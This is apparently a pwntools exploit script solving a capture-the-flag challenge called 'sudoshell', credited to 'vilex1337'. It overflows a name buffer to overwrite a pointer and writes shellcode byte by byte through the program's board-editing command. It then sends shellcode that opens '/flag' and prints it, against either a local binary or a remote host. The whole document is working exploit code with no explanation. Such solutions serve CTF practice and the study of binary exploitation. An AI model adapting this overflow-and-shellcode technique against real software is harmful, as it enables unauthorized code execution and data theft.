from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./sudoshell"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def write_shellcode():
    payload = p(0x4041a8) + asm(shellcraft.read(0, 0x4140bd, 0x1000))
    for i in range(len(payload)):
        print(hex(payload[i]))
        sla(b'> ', b'10 ' + str(0x60 + 16 + i).encode() + b' ' + str(payload[i]).encode())

def main():
    sla(b'> ', b'1')
    payload = b'a' * 0x20 + p(0x404198)[:6]
    sa(b'name? ', payload)
    write_shellcode()
    for i in range(9):
        for j in range(9):
            sla(b'> ', str(i + 1).encode() + b' ' + str(j + 1).encode() + b' ' + str(0xff).encode())
            if i == 8 and j == 7:
                break
    payload = b'\x00'
    payload += asm(shellcraft.open("/flag", 0) + shellcraft.sendfile(1, "rax", 0, 0x300))
    pause()
    sl(payload)
    check()

if __name__ == "__main__":
    main()
